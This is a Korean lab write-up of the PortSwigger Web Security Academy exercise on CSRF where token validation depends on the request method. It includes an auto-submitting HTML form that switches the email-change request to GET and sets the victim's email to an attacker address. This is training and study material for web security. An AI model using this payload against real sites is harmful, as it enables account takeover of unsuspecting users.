# 토큰 검증이 요청 메서드에 따라 달라지는 CSRF

- 원문: [Lab](https://portswigger.net/web-security/csrf/bypassing-token-validation/lab-token-validation-depends-on-request-method)
- 난이도: 🟡 중급

> 실제 라이브 인스턴스에서 직접 푼 기록이 아니라, 랩의 동작 방식을 바탕으로 정리한 풀이입니다.
> 테이블·컬럼명, 컬럼 수, 차단 목록 등 구체적인 값은 인스턴스마다 다를 수 있으니 직접 확인하며 맞추세요.

## 목표

토큰 검증이 POST에서만 동작. GET으로 바꿔 우회.

## 풀이

CSRF 토큰이 POST에서만 검증되고 GET에서는 검증되지 않는다.

1. 로그인 후 이메일 변경 요청을 Repeater로 보내 `csrf` 값을 바꾸면 거부됨을 확인.
2. "Change request method"로 GET으로 바꾸면 토큰이 더 이상 검증되지 않음을 확인.
3. GET 기반 CSRF PoC를 만들어(토큰 없이) 자동 제출:

```html
<form action="https://YOUR-LAB-ID.web-security-academy.net/my-account/change-email">
  <input type="hidden" name="email" value="attacker@evil.net">
</form>
<script>document.forms[0].submit();</script>
```

4. 이메일을 내 것과 다르게 두고 저장·전달.

## 포인트

- 메서드별로 토큰 검증이 갈리면, 검증 없는 메서드(GET)로 CSRF 성립.
